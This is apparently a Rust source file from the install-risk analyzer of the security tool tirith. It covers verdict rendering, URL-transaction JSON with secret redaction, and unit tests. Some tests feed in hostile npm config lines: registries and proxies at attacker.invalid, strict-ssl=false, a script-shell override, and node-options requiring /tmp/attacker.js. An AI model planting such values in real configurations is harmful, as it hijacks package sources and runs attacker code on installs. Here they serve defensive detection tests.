/// Render the analysis verdict for a package-manager install (human form).
fn print_plan_human(
    plan: &InstallPlan,
    online: bool,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) {
    let s = Stream::Stderr;
    eprintln!(
        "tirith install: analyzing '{}' before running it",
        install_command_for_human_with_compiled(&plan.argv, compiled),
    );
    eprintln!("  (pre-execution install-risk analysis — not a sandbox)");
    // M6 ch1 — surface the weak-signals banner up front for adapter-less backends
    // (same string the JSON envelope embeds).
    if plan.manager.lacks_registry_adapter() {
        eprintln!("  {}", plan.manager.no_registry_adapter_banner());
    }
    eprintln!();

    if plan.packages.is_empty() {
        eprintln!("  packages: none on the command line (command-shape analysis only)");
    } else {
        eprintln!("  packages:");
        for pkg in &plan.packages {
            eprintln!(
                "    - {} {} — risk {}/100 ({})",
                pkg.reference.ecosystem,
                install_value_for_human_with_compiled(&pkg.reference.name, compiled),
                pkg.risk.score,
                pkg.risk.risk_level,
            );
            // C13: the registry identity/provenance FACTS, with the caveat that
            // makes them readable as facts. Strict npm installs may require
            // this metadata; none of it says Tirith saw the bytes.
            if let Some(dist) = npm_dist_facts_of(&pkg.risk) {
                eprintln!(
                    "      registry identity: {}",
                    install_value_for_human_with_compiled(&dist.summary(), compiled),
                );
                if dist.tarball_url_rejected {
                    eprintln!(
                        "      registry identity: tarball URL REJECTED: {}",
                        install_value_for_human_with_compiled(
                            dist.tarball_rejection_reason
                                .as_deref()
                                .unwrap_or("not bound to the registry origin"),
                            compiled,
                        ),
                    );
                }
            }
        }
    }
    eprintln!();

    match plan.verdict.action {
        Action::Allow => {
            eprintln!(
                "  {}",
                tirith_core::style::green("verdict: ALLOW — no supply-chain risks found", s)
            );
        }
        Action::Warn | Action::WarnAck => {
            eprintln!(
                "  {}",
                tirith_core::style::yellow(
                    &format!(
                        "verdict: WARN — {} finding(s), acknowledgement required",
                        plan.verdict.findings.len()
                    ),
                    s,
                )
            );
        }
        Action::Block => {
            eprintln!(
                "  {}",
                tirith_core::style::bold_red(
                    &format!(
                        "verdict: BLOCK — {} finding(s), install refused",
                        plan.verdict.findings.len()
                    ),
                    s,
                )
            );
        }
    }
    for finding in &plan.verdict.findings {
        let sev = tirith_core::style::severity_label(&finding.severity, s);
        eprintln!(
            "    {} {} — {}",
            sev,
            finding.rule_id,
            tirith_core::output::sanitize_human_field_with_compiled(&finding.title, compiled)
        );
        eprintln!(
            "      {}",
            tirith_core::output::sanitize_human_field_with_compiled(&finding.description, compiled)
        );
    }

    if !plan.notes.is_empty() {
        eprintln!();
        eprintln!("  notes:");
        for note in &plan.notes {
            eprintln!(
                "    - {}",
                install_value_for_human_with_compiled(note, compiled)
            );
        }
    }
    if !online && !plan.packages.is_empty() {
        eprintln!();
        eprintln!(
            "  (offline analysis — re-run with --online to add registry-API \
             provenance signals)"
        );
    }
    eprintln!();
}

/// Write `value` as pretty JSON to stdout, returning `false` on a write failure
/// so the caller can exit non-zero. Thin wrapper over [`super::write_json_stdout`]
/// with the `tirith install` error prefix.
fn write_json_stdout<T: serde::Serialize>(value: &T) -> bool {
    super::write_json_stdout(value, "tirith install: failed to write JSON output")
}

/// Render the URL-form preflight verdict (human form).
fn print_url_preflight_human(
    url: &str,
    verdict: &Verdict,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) {
    let s = Stream::Stderr;
    eprintln!("tirith install: preflight analysis of install URL");
    eprintln!(
        "  url: {}",
        crate::cli::sanitize_provenance_url_with_compiled(url, compiled)
    );
    eprintln!("  (pre-execution URL-risk analysis — the script body is analyzed after download; not a sandbox)");
    match verdict.action {
        Action::Allow => {
            eprintln!("  {}", tirith_core::style::green("preflight: ALLOW", s));
        }
        Action::Warn | Action::WarnAck => {
            eprintln!(
                "  {}",
                tirith_core::style::yellow(
                    &format!("preflight: WARN — {} finding(s)", verdict.findings.len()),
                    s,
                )
            );
        }
        Action::Block => {
            eprintln!(
                "  {}",
                tirith_core::style::bold_red(
                    &format!("preflight: BLOCK — {} finding(s)", verdict.findings.len()),
                    s,
                )
            );
        }
    }
    for finding in &verdict.findings {
        let sev = tirith_core::style::severity_label(&finding.severity, s);
        eprintln!(
            "    {} {} — {}",
            sev,
            finding.rule_id,
            tirith_core::output::sanitize_human_field_with_compiled(&finding.title, compiled)
        );
        eprintln!(
            "      {}",
            tirith_core::output::sanitize_human_field_with_compiled(&finding.description, compiled,)
        );
    }
}

/// The URL form emits one trusted JSON document. Live JSON execution is refused
/// before network access, while inspection mode combines URL preflight and body
/// outcome instead of streaming two unrelated JSON objects.
#[cfg(unix)]
fn print_url_transaction_json(
    url: &str,
    preflight: &Verdict,
    result: Option<&runner::RunResult>,
    error: Option<&str>,
    dlp_custom_patterns: &[String],
) -> bool {
    let out = build_url_transaction_json(url, preflight, result, error, dlp_custom_patterns);
    write_json_stdout(&out)
}

#[cfg(unix)]
fn build_url_transaction_json(
    url: &str,
    preflight: &Verdict,
    result: Option<&runner::RunResult>,
    error: Option<&str>,
    dlp_custom_patterns: &[String],
) -> serde_json::Value {
    let compiled = tirith_core::redact::CompiledCustomPatterns::new_silent(dlp_custom_patterns);
    let preflight_presentation = crate::cli::prepare_verdict_presentation(preflight, &compiled);
    let outcome_presentation = result
        .and_then(|result| result.verdict.as_ref())
        .map(|verdict| crate::cli::prepare_verdict_presentation(verdict, &compiled));
    let outcome_original = outcome_presentation
        .as_ref()
        .map(|presentation| presentation.original_findings_count)
        .unwrap_or(0);
    let outcome_presented = outcome_presentation
        .as_ref()
        .map(|presentation| presentation.presented_findings_count)
        .unwrap_or(0);
    let outcome_dropped = outcome_presentation
        .as_ref()
        .map(|presentation| presentation.dropped_findings_count)
        .unwrap_or(0);
    let effective_complete = result.map(runner_effective_complete);
    let claimed_complete_without_verdict =
        result.is_some_and(|result| result.analysis_complete && result.verdict.is_none());
    let outcome = result.map(|result| {
        let effective_complete = effective_complete.unwrap_or(false);
        let receipt = result
            .presentation_receipt_with_compiled(&compiled)
            .public_view();
        let body_action = if effective_complete {
            outcome_presentation
                .as_ref()
                .map(|presentation| presentation.verdict.action)
                .unwrap_or(Action::Allow)
        } else {
            Action::Block
        };
        serde_json::json!({
            "receipt": receipt,
            "verdict": outcome_presentation.as_ref().map(|presentation| &presentation.verdict),
            "action": body_action,
            "original_findings_count": outcome_original,
            "presented_findings_count": outcome_presented,
            "dropped_findings_count": outcome_dropped,
            "analysis_complete": effective_complete,
            "analysis_incomplete": !effective_complete,
            // An incomplete --no-exec inspection is nonexecuting, not a
            // refusal. Only preserve a real runner refusal or fail closed on
            // the internally inconsistent complete-without-verdict claim.
            "refused": result.refused || claimed_complete_without_verdict,
            "executed": effective_complete && result.executed,
            "exit_code": if effective_complete {
                result.exit_code
            } else {
                Some(Action::Block.exit_code())
            },
        })
    });
    let original_findings_count = preflight_presentation
        .original_findings_count
        .saturating_add(outcome_original);
    let presented_findings_count = preflight_presentation
        .presented_findings_count
        .saturating_add(outcome_presented);
    let dropped_findings_count = preflight_presentation
        .dropped_findings_count
        .saturating_add(outcome_dropped);
    let redacted_error = error
        .map(|value| tirith_core::redact::redact_sanitize_redact_with_compiled(value, &compiled));
    let runner_error = error.is_some();
    let runner_incomplete = effective_complete.is_some_and(|complete| !complete);
    let body_action = if runner_incomplete {
        Action::Block
    } else {
        outcome_presentation
            .as_ref()
            .map(|presentation| presentation.verdict.action)
            .unwrap_or(Action::Allow)
    };
    let mut transaction_action =
        stronger_action(preflight_presentation.verdict.action, body_action);
    if runner_error || runner_incomplete {
        transaction_action = Action::Block;
    }
    let transaction_analysis_complete = !runner_error && !runner_incomplete;
    let preflight_refused =
        preflight_presentation.verdict.action == Action::Block && !preflight.bypass_honored;
    let transaction_refused = if runner_error || claimed_complete_without_verdict {
        true
    } else {
        result
            .map(|result| result.refused)
            .unwrap_or(preflight_refused)
    };
    let transaction_executed = !runner_error
        && !runner_incomplete
        && result.map(|result| result.executed).unwrap_or(false);
    let transaction_exit_code = if runner_error || runner_incomplete {
        Some(Action::Block.exit_code())
    } else {
        result
            .and_then(|result| result.exit_code)
            .or_else(|| transaction_refused.then_some(Action::Block.exit_code()))
    };
    let mut out = serde_json::json!({
        "schema_version": 2,
        "kind": "install_url",
        "url": crate::cli::sanitize_provenance_url_with_compiled(url, &compiled),
        "execution_policy": "contained_by_default",
        "action": transaction_action,
        "analysis_complete": transaction_analysis_complete,
        "analysis_incomplete": !transaction_analysis_complete,
        "runner_error": runner_error,
        "refused": transaction_refused,
        "executed": transaction_executed,
        "exit_code": transaction_exit_code,
        "preflight": preflight_presentation.verdict,
        "outcome": outcome,
        "error": redacted_error,
        "original_findings_count": original_findings_count,
        "presented_findings_count": presented_findings_count,
        "dropped_findings_count": dropped_findings_count,
    });
    append_install_policy_diagnostics_json(&mut out, &compiled);
    tirith_core::output_contract::redact_projection(
        &mut out,
        tirith_core::output_contract::Projection::InstallUrl,
        &compiled,
    );
    tirith_core::verdict::bound_json_value_for_output(out)
}

fn emit_install_policy_diagnostics_human(compiled: &tirith_core::redact::CompiledCustomPatterns) {
    for diagnostic in tirith_core::policy::drain_captured_policy_diagnostics_for_output(compiled) {
        let diagnostic =
            tirith_core::output::sanitize_human_field_with_compiled(&diagnostic, compiled);
        eprintln!("tirith install: policy diagnostic: {diagnostic}");
    }
}

fn append_install_policy_diagnostics_json(
    value: &mut serde_json::Value,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) {
    let diagnostics = tirith_core::policy::drain_captured_policy_diagnostics_for_output(compiled);
    if diagnostics.is_empty() {
        return;
    }
    if let Some(object) = value.as_object_mut() {
        object.insert(
            "policy_diagnostics_count".to_string(),
            diagnostics.len().into(),
        );
        object.insert(
            "policy_diagnostics".to_string(),
            serde_json::json!(diagnostics),
        );
    }
}

#[cfg(unix)]
fn runner_effective_complete(result: &runner::RunResult) -> bool {
    result.analysis_complete && result.verdict.is_some()
}

#[cfg(unix)]
fn stronger_action(left: Action, right: Action) -> Action {
    if left.rank() > right.rank() {
        left
    } else if right.rank() > left.rank() {
        right
    } else if matches!(left, Action::WarnAck) || matches!(right, Action::WarnAck) {
        Action::WarnAck
    } else {
        left
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Mutex;
    use tirith_core::verdict::{Finding, RuleId, Severity};

    #[test]
    fn package_manager_pipe_reader_discards_prefix_after_cap_and_drains_exactly() {
        let source = vec![b'x'; MAX_PACKAGE_MANAGER_PIPE_BYTES + 7_777];
        let projected = read_package_manager_pipe_bounded(std::io::Cursor::new(source)).unwrap();
        assert_eq!(
            projected,
            format!(
                "[child output truncated: omitted_bytes={}, max_stream_bytes={MAX_PACKAGE_MANAGER_PIPE_BYTES}]",
                MAX_PACKAGE_MANAGER_PIPE_BYTES + 7_777
            )
        );
        assert!(!projected.contains("xxxxxxxx"));
    }

    #[cfg(unix)]
    #[test]
    fn package_manager_capture_drains_both_pipes_and_preserves_exit_status() {
        let mut command = Command::new("/bin/sh");
        command.args(["-c", "printf '%200000s' x; printf '%200000s' y >&2; exit 7"]);

        let output = capture_package_manager_output_bounded(&mut command).unwrap();
        assert_eq!(output.exit_code, Some(7));
        let stdout = output.stdout.unwrap();
        let stderr = output.stderr.unwrap();
        assert!(stdout.contains("child output truncated"));
        assert!(stderr.contains("child output truncated"));
        assert!(stdout.len().saturating_add(stderr.len()) <= MAX_PACKAGE_MANAGER_JSON_CHILD_BYTES);
    }

    #[cfg(unix)]
    #[test]
    fn live_url_json_protocol_refusal_has_complete_nonexecution_schema() {
        let value = build_live_url_json_refusal();
        assert_eq!(value["action"], "block");
        assert_eq!(value["analysis_complete"], false);
        assert_eq!(value["analysis_incomplete"], true);
        assert_eq!(value["runner_error"], false);
        assert_eq!(value["refused"], true);
        assert_eq!(value["executed"], false);
        assert_eq!(value["exit_code"], 1);
        assert!(
            serde_json::to_vec(&value).unwrap().len()
                <= tirith_core::verdict::MAX_PRESENTATION_BYTES
        );
    }

    #[cfg(unix)]
    #[test]
    fn install_url_json_redacts_url_and_error_with_frozen_plan() {
        let canary = "C02_INSTALL_URL_CANARY";
        let github = format!("ghp_{}", "a1B2c3D4".repeat(5));
        let provider_token = "provider-token-0123456789";
        let patterns = vec![regex::escape(canary)];
        let preflight = Verdict::allow_fast(1, Default::default());
        let value = build_url_transaction_json(
            &format!(
                "https://user:password@mainnet.infura.io/v3/{provider_token}?token={canary}#fragment"
            ),
            &preflight,
            None,
            Some(&format!(
                "download failed for {}\u{200b}{} and {}\u{1b}[31m{}",
                &canary[..11],
                &canary[11..],
                &github[..18],
                &github[18..]
            )),
            &patterns,
        );
        let serialized = serde_json::to_string(&value).unwrap();

        for secret in [canary, provider_token, "user:password"] {
            assert!(
                !serialized.contains(secret),
                "install URL JSON leaked {secret}"
            );
        }
        assert!(!serialized.contains(&github));
        assert_eq!(value["url"], "https://infura.io/v3");
        let error = value["error"].as_str().unwrap();
        assert!(error.contains("[REDACTED:custom]"), "{error}");
        assert!(error.contains("[REDACTED:GitHub PAT]"), "{error}");
    }

    #[cfg(unix)]
    #[test]
    fn install_url_nested_receipt_uses_shared_url_dlp_and_body_block_wins() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let canary = "C02_INSTALL_RECEIPT_CANARY";
        let provider_token = "provider-token-0123456789";
        let patterns = vec![regex::escape(canary)];
        let _capture = tirith_core::policy::PolicyDiagnosticCapture::start();
        tirith_core::policy::freeze_captured_policy_dlp_patterns(&[]);
        tirith_core::policy::freeze_captured_policy_dlp_patterns(&patterns);
        let presentation_patterns = tirith_core::policy::captured_policy_dlp_patterns_or(&[]);
        let preflight = Verdict::allow_fast(1, Default::default());
        let body = Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::PrivateKeyExposed,
                severity: Severity::Critical,
                title: "body block".to_string(),
                description: "no-exec body decision".to_string(),
                evidence: Vec::new(),
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Default::default(),
        );
        let result = runner::RunResult {
            receipt: tirith_core::receipt::Receipt {
                url: format!(
                    "https://user:password@mainnet.infura.io/v3/{provider_token}?token={canary}#fragment"
                ),
                final_url: Some(format!(
                    "https://eth-mainnet.g.alchemy.com/v2/{provider_token}?token={canary}"
                )),
                redirects: vec![format!(
                    "https://rpc.ankr.com/eth/{provider_token}?token={canary}"
                )],
                sha256: "d".repeat(64),
                size: 1,
                domains_referenced: vec!["example.test".to_string()],
                paths_referenced: vec![format!("/private/{canary}/wallet.json")],
                analysis_method: "policy-complete:sh".to_string(),
                privilege: "normal".to_string(),
                timestamp: "2026-08-09T00:00:00Z".to_string(),
                cwd: Some(format!("/private/{canary}")),
                git_repo: Some(format!(
                    "https://user:password@github.com/org/repo?token={canary}#fragment"
                )),
                git_branch: Some(format!("branch-{canary}")),
            },
            verdict: Some(body),
            analysis_complete: true,
            refused: false,
            executed: false,
            exit_code: None,
        };

        let value = build_url_transaction_json(
            "https://example.test/install.sh",
            &preflight,
            Some(&result),
            None,
            &presentation_patterns,
        );
        let serialized = serde_json::to_string(&value).unwrap();

        assert_eq!(value["action"], "block");
        assert_eq!(value["outcome"]["action"], "block");
        assert_eq!(value["refused"], false);
        assert_eq!(value["executed"], false);
        for secret in [
            canary,
            provider_token,
            "user:password",
            "token=",
            "#fragment",
        ] {
            assert!(
                !serialized.contains(secret),
                "nested receipt leaked {secret}"
            );
        }
        assert!(serialized.contains("[REDACTED:custom]"));
    }

    #[cfg(unix)]
    #[test]
    fn install_url_runner_error_is_explicit_and_identical_after_fallback() {
        let canary = "C02_INSTALL_RUNNER_ERROR_CANARY";
        let patterns = vec![regex::escape(canary)];
        let preflight = Verdict::allow_fast(1, Default::default());
        let ordinary = build_url_transaction_json(
            "https://example.test/install.sh",
            &preflight,
            None,
            Some(&format!("runner failed for {canary}")),
            &patterns,
        );
        let error = format!("runner failed for {canary}: {}", "flood".repeat(100_000));

        let fallback = build_url_transaction_json(
            "https://example.test/install.sh",
            &preflight,
            None,
            Some(&error),
            &patterns,
        );
        let ordinary_text = serde_json::to_string(&ordinary).unwrap();
        let pretty = serde_json::to_string_pretty(&fallback).unwrap();

        assert!(pretty.len() < tirith_core::verdict::MAX_PRESENTATION_BYTES);
        assert!(!ordinary_text.contains(canary));
        assert!(!pretty.contains(canary));
        for field in [
            "action",
            "analysis_complete",
            "analysis_incomplete",
            "runner_error",
            "refused",
            "executed",
            "exit_code",
        ] {
            assert_eq!(
                fallback["summary"][field], ordinary[field],
                "compact fallback changed transaction field {field}"
            );
        }
        assert_eq!(ordinary["action"], "block");
        assert_eq!(ordinary["analysis_complete"], false);
        assert_eq!(ordinary["analysis_incomplete"], true);
        assert_eq!(ordinary["runner_error"], true);
        assert_eq!(ordinary["refused"], true);
        assert_eq!(ordinary["executed"], false);
        assert_eq!(ordinary["exit_code"], 1);
    }

    #[cfg(unix)]
    #[test]
    fn install_url_incomplete_no_exec_is_block_action_nonexecuted_and_exit_one() {
        let preflight = Verdict::allow_fast(1, Default::default());
        let patterns = vec!["C02_INSTALL_INCOMPLETE_PATTERN".to_string()];
        let result = runner::RunResult {
            receipt: tirith_core::receipt::Receipt {
                url: "https://example.test/install.sh".to_string(),
                final_url: None,
                redirects: Vec::new(),
                sha256: "e".repeat(64),
                size: 1,
                domains_referenced: Vec::new(),
                paths_referenced: (0..2_000)
                    .map(|index| format!("/incomplete-flood/{index}/{}", "x".repeat(200)))
                    .collect(),
                analysis_method: "static-incomplete:unsupported-interpreter".to_string(),
                privilege: "normal".to_string(),
                timestamp: "2026-08-09T00:00:00Z".to_string(),
                cwd: None,
                git_repo: None,
                git_branch: None,
            },
            verdict: None,
            analysis_complete: false,
            refused: false,
            executed: false,
            exit_code: None,
        };

        let value = build_url_transaction_json(
            "https://example.test/install.sh",
            &preflight,
            Some(&result),
            None,
            &patterns,
        );

        let pretty = serde_json::to_string_pretty(&value).unwrap();
        assert!(pretty.len() < tirith_core::verdict::MAX_PRESENTATION_BYTES);
        assert_eq!(value["summary"]["action"], "block");
        assert_eq!(value["summary"]["analysis_complete"], false);
        assert_eq!(value["summary"]["analysis_incomplete"], true);
        assert_eq!(value["summary"]["runner_error"], false);
        assert_eq!(value["summary"]["refused"], false);
        assert_eq!(value["summary"]["executed"], false);
        assert_eq!(value["summary"]["exit_code"], 1);
    }

    #[cfg(unix)]
    #[test]
    fn install_url_claimed_complete_without_verdict_fails_closed_everywhere() {
        let preflight = Verdict::allow_fast(1, Default::default());
        let result = runner::RunResult {
            receipt: tirith_core::receipt::Receipt {
                url: "https://example.test/install.sh".to_string(),
                final_url: None,
                redirects: Vec::new(),
                sha256: "f".repeat(64),
                size: 1,
                domains_referenced: Vec::new(),
                paths_referenced: Vec::new(),
                analysis_method: "claimed-complete-without-verdict".to_string(),
                privilege: "normal".to_string(),
                timestamp: "2026-08-10T00:00:00Z".to_string(),
                cwd: None,
                git_repo: None,
                git_branch: None,
            },
            verdict: None,
            analysis_complete: true,
            refused: false,
            executed: true,
            exit_code: Some(0),
        };

        assert!(!runner_effective_complete(&result));
        let value = build_url_transaction_json(
            "https://example.test/install.sh",
            &preflight,
            Some(&result),
            None,
            &[],
        );

        assert_eq!(value["action"], "block");
        assert_eq!(value["analysis_complete"], false);
        assert_eq!(value["analysis_incomplete"], true);
        assert_eq!(value["refused"], true);
        assert_eq!(value["executed"], false);
        assert_eq!(value["exit_code"], 1);
        assert_eq!(value["outcome"]["action"], "block");
        assert_eq!(value["outcome"]["analysis_complete"], false);
        assert_eq!(value["outcome"]["analysis_incomplete"], true);
        assert_eq!(value["outcome"]["refused"], true);
        assert_eq!(value["outcome"]["executed"], false);
        assert_eq!(value["outcome"]["exit_code"], 1);
    }

    #[cfg(unix)]
    #[test]
    fn install_url_json_is_bounded_and_keeps_late_critical_after_low_flood() {
        let mut findings = (0..400)
            .map(|index| Finding {
                rule_id: RuleId::ConfigInjection,
                severity: Severity::Low,
                title: format!("low {index}"),
                description: "low detail ".repeat(2_000),
                evidence: Vec::new(),
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            })
            .collect::<Vec<_>>();
        findings.push(Finding {
            rule_id: RuleId::PrivateKeyExposed,
            severity: Severity::Critical,
            title: "late install critical".to_string(),
            description: "must survive the URL transaction cap".to_string(),
            evidence: Vec::new(),
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
        let preflight = Verdict::from_findings(findings, 3, Default::default());
        let raw_count = preflight.findings.len();
        let result = runner::RunResult {
            receipt: tirith_core::receipt::Receipt {
                url: "https://example.test/install.sh".to_string(),
                final_url: None,
                redirects: Vec::new(),
                sha256: "b".repeat(64),
                size: 1,
                domains_referenced: Vec::new(),
                paths_referenced: (0..2_000)
                    .map(|index| format!("/receipt-flood/{index}/{}", "x".repeat(200)))
                    .collect(),
                analysis_method: "policy-complete:sh".to_string(),
                privilege: "normal".to_string(),
                timestamp: "2026-08-09T00:00:00Z".to_string(),
                cwd: Some("/private/raw/cwd".to_string()),
                git_repo: None,
                git_branch: None,
            },
            verdict: Some(Verdict::allow_fast(1, Default::default())),
            analysis_complete: true,
            refused: true,
            executed: false,
            exit_code: Some(1),
        };

        let value = build_url_transaction_json(
            "https://example.test/install.sh",
            &preflight,
            Some(&result),
            None,
            &[],
        );
        let pretty = serde_json::to_string_pretty(&value).unwrap();

        assert!(pretty.len() < tirith_core::verdict::MAX_PRESENTATION_BYTES);
        assert!(pretty.contains("private_key_exposed"), "{pretty}");
        assert!(pretty.contains("late install critical"), "{pretty}");
        assert_eq!(preflight.findings.len(), raw_count);
        assert_eq!(
            value["summary"]["original_findings_count"],
            raw_count as u64
        );
        assert!(value["summary"]["dropped_findings_count"]
            .as_u64()
            .is_some_and(|count| count > 0));
        assert_eq!(value["summary"]["refused"], true);
        assert_eq!(value["summary"]["executed"], false);
        assert_eq!(value["summary"]["exit_code"], 1);
    }

    /// A fake [`InstallRunner`] — records the argv and returns a canned exit code,
    /// never spawning a process (installs nothing, no network).
    struct FakeRunner {
        exit_code: Option<i32>,
        /// Canned stdout/stderr for capture-mode tests.
        stdout: Option<String>,
        stderr: Option<String>,
        execution: std::cell::RefCell<Option<PreparedPackageManagerExecution>>,
        seen: Mutex<Vec<(String, Vec<String>, bool)>>,
    }
    const TEST_MANAGER_EXECUTABLE_SHA256: &str =
        "0000000000000000000000000000000000000000000000000000000000000000";
    impl FakeRunner {
        fn new(exit_code: Option<i32>) -> Self {
            Self {
                exit_code,
                stdout: None,
                stderr: None,
                execution: std::cell::RefCell::new(None),
                seen: Mutex::new(Vec::new()),
            }
        }
        fn with_capture(mut self, stdout: &str, stderr: &str) -> Self {
            self.stdout = Some(stdout.to_string());
            self.stderr = Some(stderr.to_string());
            self
        }
        fn with_authorization(self, authorization: PreparedPackageManagerExecution) -> Self {
            *self.execution.borrow_mut() = Some(authorization);
            self
        }
    }
    impl InstallRunner for FakeRunner {
        fn authorize_before_checkpoint(
            &self,
            program: &str,
            args: &[String],
        ) -> std::io::Result<()> {
            if let Some(authorization) = self.execution.borrow_mut().take() {
                let _authorization = authorize_package_manager_spawn(
                    authorization,
                    program,
                    args,
                    TEST_MANAGER_EXECUTABLE_SHA256,
                    Timestamp::now(),
                )
                .map_err(|error| std::io::Error::other(error.to_string()))?;
            }
            Ok(())
        }

        fn run(
            &self,
            program: &str,
            args: &[String],
            capture: bool,
        ) -> std::io::Result<InstallRunOutput> {
            self.seen
                .lock()
                .unwrap()
                .push((program.to_string(), args.to_vec(), capture));
            Ok(InstallRunOutput {
                exit_code: self.exit_code,
                stdout: if capture { self.stdout.clone() } else { None },
                stderr: if capture { self.stderr.clone() } else { None },
            })
        }
    }

    fn prepared_execution_for(
        plan: &InstallPlan,
        policy: &Policy,
    ) -> PreparedPackageManagerExecution {
        prepared_execution_for_argv(&plan.argv, policy)
    }

    fn prepared_execution_for_argv(
        argv: &InstallArgv,
        policy: &Policy,
    ) -> PreparedPackageManagerExecution {
        prepared_execution_for_argv_and_sha256(argv, policy, TEST_MANAGER_EXECUTABLE_SHA256)
    }

    fn prepared_execution_for_bound_executable(
        argv: &InstallArgv,
        policy: &Policy,
        executable: &InstallExecutableBinding,
    ) -> PreparedPackageManagerExecution {
        prepared_execution_for_argv_and_sha256(argv, policy, &executable.sha256_hex())
    }

    fn prepared_execution_for_argv_and_sha256(
        argv: &InstallArgv,
        policy: &Policy,
        executable_sha256: &str,
    ) -> PreparedPackageManagerExecution {
        let binding = InstallBoundaryBinding::from_execution(argv, Some(executable_sha256));
        let authorization = prepare_local_install_authorization::<
            tirith_core::task_boundary::PackageManagerExecutionBoundary,
        >(&binding, policy)
        .expect("test execution authorization must prepare");
        PreparedPackageManagerExecution {
            binding,
            authorization,
        }
    }

    fn allow_verdict() -> Verdict {
        Verdict::from_findings(vec![], 3, Default::default())
    }

    fn warn_verdict() -> Verdict {
        Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::ThreatSuspiciousPackage,
                severity: Severity::Medium,
                title: "t".to_string(),
                description: "d".to_string(),
                evidence: vec![],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Default::default(),
        )
    }

    fn block_verdict() -> Verdict {
        Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::ThreatMaliciousPackage,
                severity: Severity::Critical,
                title: "t".to_string(),
                description: "d".to_string(),
                evidence: vec![],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Default::default(),
        )
    }

    #[test]
    fn install_source_package_manager_mapping() {
        assert_eq!(
            InstallSource::Npm.package_manager(),
            Some(PackageManager::Npm)
        );
        assert_eq!(
            InstallSource::Pip.package_manager(),
            Some(PackageManager::Pip)
        );
        assert_eq!(
            InstallSource::Cargo.package_manager(),
            Some(PackageManager::Cargo)
        );
        // M6 ch1 — the 8 new backends map one-to-one onto `PackageManager`.
        assert_eq!(
            InstallSource::Apt.package_manager(),
            Some(PackageManager::Apt)
        );
        assert_eq!(
            InstallSource::Brew.package_manager(),
            Some(PackageManager::Brew)
        );
        assert_eq!(
            InstallSource::Dnf.package_manager(),
            Some(PackageManager::Dnf)
        );
        assert_eq!(
            InstallSource::Yum.package_manager(),
            Some(PackageManager::Yum)
        );
        assert_eq!(
            InstallSource::Pacman.package_manager(),
            Some(PackageManager::Pacman)
        );
        assert_eq!(
            InstallSource::Scoop.package_manager(),
            Some(PackageManager::Scoop)
        );
        assert_eq!(
            InstallSource::Docker.package_manager(),
            Some(PackageManager::Docker)
        );
        assert_eq!(
            InstallSource::Go.package_manager(),
            Some(PackageManager::Go)
        );
        assert_eq!(InstallSource::Url.package_manager(), None);
    }

    #[test]
    fn source_config_parsers_reject_custom_and_accept_official_origins() {
        assert_eq!(
            null_device_path(),
            if cfg!(windows) { "nul" } else { "/dev/null" }
        );
        assert_eq!(
            npm_config_source_issue("registry=https://registry.npmjs.org/\n"),
            None
        );
        assert_eq!(
            npm_config_source_issue("registry[]=https://registry.npmjs.org/\n"),
            None
        );
        assert_eq!(
            npm_config_source_issue("@public:registry=https://registry.npmjs.org/\n"),
            None
        );
        assert!(npm_config_source_issue("@private:registry=https://attacker.invalid/\n").is_some());
        assert!(npm_config_source_issue("globalconfig=/tmp/attacker.npmrc\n").is_some());
        assert!(npm_config_source_issue("userconfig = ./alternate.npmrc\n").is_some());
        assert!(npm_config_source_issue("proxy=http://attacker.invalid:8080\n").is_some());
        assert!(npm_config_source_issue("proxy[]=http://attacker.invalid:8080\n").is_some());
        assert!(npm_config_source_issue("https-proxy=http://attacker.invalid:8080\n").is_some());
        assert!(npm_config_source_issue("https-proxy[]=http://attacker.invalid:8080\n").is_some());
        assert!(npm_config_source_issue("cafile=attacker-ca.pem\n").is_some());
        assert!(npm_config_source_issue("cafile[]=attacker-ca.pem\n").is_some());
        assert!(npm_config_source_issue("ca[]=attacker-ca-pem\n").is_some());
        assert!(npm_config_source_issue("strict-ssl=false\n").is_some());
        assert!(npm_config_source_issue("strict-ssl[]=false\n").is_some());
        assert!(npm_config_source_issue("strict-ssl=false # comment\n").is_some());
        assert!(npm_config_source_issue("\"strict-ssl\"=\"false\"\n").is_some());
        assert!(npm_config_source_issue("'\"strict-ssl\"'=false\n").is_some());
        assert!(npm_config_source_issue("\"registry\"=\"https://attacker.invalid/\"\n").is_some());
        assert!(npm_config_source_issue("registry[]=https://attacker.invalid/\n").is_some());
        assert!(npm_config_source_issue("registry[][]=https://attacker.invalid/\n").is_some());
        assert_eq!(
            npm_config_source_issue("\"registry\"=\"https://registry.npmjs.org/\"\n"),
            None
        );
        assert!(npm_config_source_issue("\u{feff}registry=https://attacker.invalid/\n").is_some());
        assert!(
            npm_config_source_issue("\u{feff}@evil:registry=https://attacker.invalid/\n").is_some()
        );
        assert!(npm_config_source_issue(
            r#""@ev\u0069l:registry"="https://attacker.invalid/"
"#
        )
        .is_some());
        assert!(
            npm_config_source_issue("'\"@evil:registry\"'=https://attacker.invalid/\n").is_some()
        );
        assert!(npm_config_source_issue("@evil:registry[]=https://attacker.invalid/\n").is_some());
        assert!(npm_config_source_issue("strict-ssl#ignored=false\n").is_some());
        assert!(
            npm_config_source_issue("@evil:registry#ignored=https://attacker.invalid/\n").is_some()
        );
        assert!(npm_config_source_issue("script-shell=/tmp/attacker-shell\n").is_some());
        assert!(npm_config_source_issue("script-shell[]=/tmp/attacker-shell\n").is_some());
        assert!(npm_config_source_issue("node-options=--require=/tmp/attacker.js\n").is_some());
        assert!(npm_config_source_issue("node-options[]=--require=/tmp/attacker.js\n").is_some());

        assert_eq!(
            pip_config_source_issue("[global]\nindex-url = https://pypi.org/simple/\n"),
            None
        );
        assert_eq!(
            pip_config_source_issue("[global]\nno-index = false\n"),
            None
        );
